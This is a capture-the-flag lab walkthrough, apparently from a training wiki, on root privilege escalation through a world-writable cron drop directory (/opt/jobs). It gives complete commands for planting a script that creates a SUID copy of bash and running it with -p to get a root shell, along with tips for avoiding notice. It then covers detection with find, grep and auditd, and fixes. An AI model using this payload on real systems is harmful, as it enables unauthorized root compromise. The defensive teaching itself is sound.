# C02 · Station C — The Writable Drop Directory

> **Chapter 02 · "The 60-Second Window"** · Station C of 5 · Difficulty ★★☆☆
> **Host:** `hollow-backup-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`

Station A taught you that if a root cron script is world-writable, you win by editing the script. Station C teaches a sharper lesson: **you don't need to edit a single file to pwn a directory full of them.** You just need the directory itself to be writable.

If you haven't done it yet, start with [[Chapter-02-Overview]]. The deep dive on *why* the SUID-bash payload works lives in [[C01-Station-A-GTFOBins-find]] (payload mechanics) and [[C02-Station-A-Writable-Cron-Script]] (first use in a cron context).

---

## 1. Mission brief (in-world)

The nightly "maintenance jobs" box drops scripts in `/opt/jobs/` and runs them every minute as root — a classic pattern lifted from `/etc/cron.hourly`. Someone left that drop directory wide open for "convenience" during an incident and never put it back. Walk into the opening, drop a job of your own, and let root's own scheduler run it for you.

---

## 2. Recon

You're `labuser1`. Start by asking the two questions every cron-privesc target gets: **what runs on a schedule, and does anything it touch me own write access to?**

```bash
cat /etc/cron.d/rtr-jobs
```

Expected output:

```text
* * * * * root /usr/local/sbin/run-jobs.sh
```

The five time fields `* * * * *` are **minute · hour · day-of-month · month · day-of-week**; each `*` means "every," so the job fires every minute, forever. The sixth field, `root`, is the one that matters — `/etc/cron.d/*` and `/etc/crontab` entries carry an explicit **user** column, and this one is `root`. The last field is the command.

The entry file itself is fine. Prove it:

```bash
ls -la /etc/cron.d/rtr-jobs
```

```text
-rw-r--r-- 1 root root 42 Jan  1 12:00 /etc/cron.d/rtr-jobs
```

`-l` is long listing (perms, owner, group, size, mtime); `-a` includes dotfiles (habit).

The entry is `-rw-r--r--` (0644), root-owned — can't touch it. So the bug isn't the schedule; it's downstream. Follow the command.

```bash
cat /usr/local/sbin/run-jobs.sh
```

```text
#!/bin/bash
# run every maintenance job in the drop dir, as root
for s in /opt/jobs/*.sh; do [ -r "$s" ] && /bin/bash "$s"; done
```

Read that script like a defender. Line by line:

- `for s in /opt/jobs/*.sh; do ... done` — the shell **globs** `/opt/jobs/*.sh` and loops over the matches.
- `[ -r "$s" ]` — is `$s` readable by the effective user (here, root)? Almost always true.
- `/bin/bash "$s"` — execute the matched file with bash. **This is root's shell interpreting someone else's file.**

Check the runner's own perms:

```bash
ls -la /usr/local/sbin/run-jobs.sh
```

```text
-rwxr-xr-x 1 root root 108 Jan  1 12:00 /usr/local/sbin/run-jobs.sh
```

`0755`, root-owned — locked. The surface keeps shrinking: schedule is tight, runner is tight, but the runner **reaches out to a directory**. Check it.

```bash
ls -ld /opt/jobs
```

```text
drwxrwxrwx 2 root root 4096 Jan  1 12:00 /opt/jobs
```

`-d` is essential here — it shows the directory **itself**, not its contents. The leading `d` in the output says "directory," then nine mode bits: `rwxrwxrwx` = `0777`. **Every triplet is read + write + execute.** Group and other (which includes you) can write to this directory. That `w` is the bug.

While you're at it, enumerate what's already in there:

```bash
ls -la /opt/jobs
```

```text
total 12
drwxrwxrwx 2 root root 4096 Jan  1 12:00 .
drwxr-xr-x 1 root root 4096 Jan  1 12:00 ..
-rwxr-xr-x 1 root root   23 Jan  1 12:00 00-heartbeat.sh
```

A single perfectly-locked `00-heartbeat.sh`. You can't modify it (`-rwxr-xr-x` plus root ownership). But you can add new files next to it, because the **containing directory** is `0777`.

That is the whole point of Station C:

> **Directory perms and file perms are two independent rule sets.** The write bit on a *directory* is permission to **create / delete / rename entries** inside it — not permission to edit the files already there. On a `0777` directory full of `0644` root-owned files, every one of those files is "unmodifiable" and yet the directory is wide open for new arrivals.

---

## 3. The flaw (one sentence)

The runner `/usr/local/sbin/run-jobs.sh` executes `/bin/bash` on every `*.sh` it finds inside the `0777` `/opt/jobs/` directory, so anything you drop there runs as root within 60 seconds.

---

## 4. The exploit

Three steps: **plant**, **wait**, **collect**.

### Step 1 — plant the job

Write a new shell script into `/opt/jobs/`. The payload is the classic SUID-bash primitive (same move used in [[C02-Station-A-Writable-Cron-Script]] and everywhere in Chapter 01 — see [[C01-Station-A-GTFOBins-find]] for the full mechanic). Short version: when root creates a copy of `/bin/bash` and sets the SUID bit, that copy will spawn with `euid=0` for any user who executes it, as long as you pass `-p` so bash doesn't drop privileges.

Use a **heredoc** so bash doesn't quote-eat your `$` signs. The `'EOF'` with single quotes around the delimiter is the key detail — it tells bash **not** to expand variables inside the heredoc, so what you write is what lands in the file:

```bash
cat > /opt/jobs/zz-pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
```

Line by line:

- `cat > /opt/jobs/zz-pwn.sh` — redirect stdout of `cat` into a new file; `>` truncates and writes.
- `<<'EOF'` — open a heredoc; the single-quoted `EOF` disables variable expansion.
- `cp /bin/bash /tmp/rootbash` — make a root-owned copy of bash in a world-readable place.
- `chmod 6777 /tmp/rootbash` — leading `6` sets **SUID (4) + SGID (2)**; `777` is `rwx` for everyone. SUID means "run as the file's owner (root) regardless of who launched it."
- `EOF` — close the heredoc.

Name it `zz-pwn.sh` for a reason: `*.sh` sorts alphabetically, `zz-` lands at the end, and `00-heartbeat.sh` still runs normally so nothing looks obviously wrong in logs. Optionally match the existing file's mode so a casual `ls` doesn't stand out — the runner uses `/bin/bash "$s"` so `+x` isn't required, but it's good hygiene:

```bash
chmod +x /opt/jobs/zz-pwn.sh
ls -la /opt/jobs/zz-pwn.sh
```

```text
-rwxr-xr-x 1 labuser1 labuser1 71 Jan  1 12:00 /opt/jobs/zz-pwn.sh
```

Owned by you, world-readable (so `[ -r "$s" ]` passes), ending in `.sh` (so the glob picks it up).

### Step 2 — wait

```bash
# Watch the clock. The job fires on the top of every minute.
date
```

Up to 60 seconds. If this is `:59`, you'll be root in 1s; if it's `:01`, it's a full 59s. No action needed from you.

### Step 3 — collect

Once the tick passes, verify the payload ran:

```bash
ls -la /tmp/rootbash
```

```text
-rwsrwsrwx 1 root root 1446024 Jan  1 12:01 /tmp/rootbash
```

The `s` in `-rwsrwsrwx` (positions 4 and 7) is the SUID and SGID bit showing up where the `x` normally sits. Owner is `root`. Now take the shell:

```bash
/tmp/rootbash -p
```

- `-p` — **preserve privileges**. Without it, bash notices `euid != uid` on startup and drops `euid` back to `uid` as a safety measure. `-p` disables that, leaving you with `euid=0`.

Prove it, read the flag, and you're done:

```bash
id
# uid=1000(labuser1) gid=1000(labuser1) euid=0(root) groups=...
cat /root/flag.txt
# R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

---

## 5. Why it works (the mechanic)

The chain in one line: **writable directory → attacker drops file → root cron's glob picks it up → root bash executes it → SUID bash copy → interactive root shell.**

The trust boundary here is the **directory**, not any file inside it. The author of `run-jobs.sh` thought "I'll only put trusted scripts in `/opt/jobs/`." The permissions they shipped, though, say "anyone can put anything in `/opt/jobs/`." The glob doesn't care which of those statements was intended; it iterates whatever is actually there.

Timeline of a successful exploit:

| Time | Who | What |
|------|-----|------|
| T=0 | `labuser1` (you) | heredoc-writes `/opt/jobs/zz-pwn.sh` with the SUID-bash payload |
| T<60s | `cron` daemon | wakes at the next minute boundary, reads `/etc/cron.d/rtr-jobs`, forks a job as uid=0 |
| T<60s | `/usr/local/sbin/run-jobs.sh` (root) | shell expands `/opt/jobs/*.sh` to `00-heartbeat.sh zz-pwn.sh`, loops |
| T<60s | `/bin/bash /opt/jobs/zz-pwn.sh` (root) | `cp /bin/bash /tmp/rootbash; chmod 6777 /tmp/rootbash` — creates SUID-bash |
| T<60s | cron job exits | artefact `/tmp/rootbash` persists; root process ends |
| T=now | `labuser1` (you) | `/tmp/rootbash -p` → kernel honors SUID, bash keeps `euid=0` |
| T=now | `rootbash` | you have a shell as euid=0; `cat /root/flag.txt` works |

Three facts have to be true for the exploit to land: (1) a root process executes code from a path you can write, (2) the glob includes **new** files, not just a hardcoded whitelist, and (3) the payload leaves a **persistent** side effect (SUID bash) that outlives the cron job. Break any one of them and the station is hardened — see §8.

---

## 6. Pitfalls

Common ways a reader stalls, roughly in the order they trip people up:

1. **Appending to someone else's file.** You own the *entry* `/opt/jobs/zz-pwn.sh` because you created it — you do **not** own `00-heartbeat.sh`, and `echo 'payload' >> /opt/jobs/00-heartbeat.sh` will fail with `Permission denied`. The directory write bit lets you add and remove *entries*, not edit other users' files. Create a new file.
2. **Heredoc with unquoted `EOF` eating your `$` signs.** `<<EOF` (no quotes) tells bash to expand variables inside the body — a literal `$PATH` or `$(whoami)` in your payload will be eaten. Always use `<<'EOF'` for payloads unless you specifically want expansion.
3. **Forgetting `-p` on the SUID bash.** `/tmp/rootbash` without `-p` drops privileges on startup. `id` will show your original uid and you'll conclude the exploit failed. It didn't — you gave root back. Always `/tmp/rootbash -p`.
4. **Stale `rootbash` from a previous station + sticky `/tmp`.** If you pwned Station A ten minutes ago, `/tmp/rootbash` already exists and running it today "proves" the *last* exploit. And `/tmp` is mode `1777` — the leading `1` is the sticky bit, which means **only the file's owner (root) can delete it**, so you can't clean up as `labuser1`. Either `rm /tmp/rootbash` from inside your last root shell, or write to a fresh path like `/tmp/rootbash-C`.
5. **`mkdir` where you meant `cat` — `cp SRC DEST` is directory-aware.** Typo'ing `mkdir /tmp/rootbash` before the cron fires will leave `/tmp/rootbash` as a *directory*, and `cp /bin/bash /tmp/rootbash` then copies bash *into* it as `/tmp/rootbash/bash`, not over it. Your `rootbash -p` will say "is a directory." Not an error, just a surprise — delete the directory (as root!) and try again.

---

## 7. Blue-team: detect

Three audit layers: filesystem perms, static review of what cron runs, and runtime auditing.

**Find every world-writable directory on the system.**

```bash
find / -type d -perm -0002 ! -path '/proc/*' ! -path '/sys/*' 2>/dev/null
```

| Flag | What it does |
|------|--------------|
| `/` | start from root — scan everything |
| `-type d` | match directories only |
| `-perm -0002` | match any directory where **at least** the "other write" bit is set (the leading `-` means "all these bits present") |
| `! -path '/proc/*'` | prune `/proc` (full of noise, expected perms) |
| `! -path '/sys/*'` | prune `/sys` for the same reason |
| `2>/dev/null` | drop `Permission denied` chatter |

Expected hit for this station:

```text
/opt/jobs
/opt/data           # Station E
/opt/maint/bin      # Station D
/tmp                # legitimately sticky-writable
/var/tmp            # legitimately sticky-writable
```

Then **cross-reference** against what cron executes. This one-liner extracts the command field from every active line in `/etc/crontab` and `/etc/cron.d/*`:

```bash
grep -hE '^[^#]' /etc/crontab /etc/cron.d/* 2>/dev/null | awk '{for (i=6; i<=NF; i++) printf "%s ", $i; print ""}' | sort -u
```

Each script printed is a root cron entry point. Open each one and look for `source`, `.`, bare command names, and — for Station C — globs over directories:

```bash
grep -RE '\*\.sh|\*\.py|run-parts|\*.conf' /usr/local/sbin /opt 2>/dev/null
```

With **auditd**, watch the drop dir for new files:

```text
-w /opt/jobs -p wa -k rtr_dropdir
```

- `-w /opt/jobs` — watch this path
- `-p wa` — trigger on **w**rite and **a**ttribute change
- `-k rtr_dropdir` — tag matching events with this key for `ausearch -k rtr_dropdir`

An `openat` or `creat` by a non-root uid under `/opt/jobs` is almost always malicious here — `00-heartbeat.sh` doesn't re-create itself.

---

## 8. Blue-team: fix

Restore the directory to root-only write:

```bash
chown root:root /opt/jobs
chmod 0755 /opt/jobs
```

- `chown root:root /opt/jobs` — set user and group owner to root. Harmless since it already is, but included for completeness after an incident.
- `chmod 0755 /opt/jobs` — `rwxr-xr-x`. Owner (root) can add/remove entries; everyone else can only `ls` and `cd` into it.

Confirm:

```bash
ls -ld /opt/jobs
# drwxr-xr-x 2 root root 4096 ... /opt/jobs
```

Structural hardening, in rough order of impact:

- **Never let a user-writable directory be executed by a root cron.** If users must submit jobs, land them in a **staging** area and have a separate root process copy vetted scripts into the privileged drop dir.
- **Make the runner explicit about what it trusts.** Instead of `for s in /opt/jobs/*.sh`, either hardcode the list (`for s in cleanup.sh heartbeat.sh backup.sh`) or require each script to be root-owned: `[ "$(stat -c %U "$s")" = "root" ] || continue`.
- **Run the cron as a lower-privileged service account.** Station C is a disaster because the cron is `root`. A dedicated `jobs` user caps the blast radius.

---

## 9. What you learned

- **Directory write ≠ file write.** A `0777` directory on top of locked files lets an attacker *add* and *delete* entries, not edit them — and for a glob-then-execute pattern, "add" is all it takes. Same class in cron (`/etc/cron.hourly`, `/etc/cron.daily`) and non-cron contexts (`/etc/profile.d`, `/etc/sudoers.d`, `/etc/ld.so.conf.d`, `/etc/apt/sources.list.d`, systemd dropin dirs `/etc/systemd/system/*.d/`).
- **The trust boundary follows the glob.** When you see `for x in dir/*` in a privileged script, audit **the directory**, not the existing files. Same pattern in `run-parts /etc/cron.hourly` and `include /etc/nginx/conf.d/*.conf`.
- **"Locked script + writable input" is a bug family.** Station C is a twin of [[C02-Station-B-Writable-Sourced-Config]] (writable config the script sources) and a cousin of [[C02-Station-D-Cron-PATH-Hijack]] (writable dir on the script's `$PATH`). The outer script is always fine; the attacker goes after what the script **reaches for**.
- **The SUID-bash payload is universal glue.** Any time you can make root run one command, `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` + `/tmp/rootbash -p` turns that single shot into an interactive root shell — see [[SUID-Privesc-Reference]] for the catalog.
- **Patience is a primitive.** Chapter 01 taught "run the binary now"; Chapter 02 teaches "plant, wait ≤60s, collect." See [[Cron-Privesc-Reference]] for the cheat-sheet across all five stations and [[Blue-Team-Playbook]] for the defender's side.

When you've got the flag, head back to [[Chapter-02-Overview]] and try the remaining paths. Each one is a different writable **thing** that root trusts; same lesson, different surface.
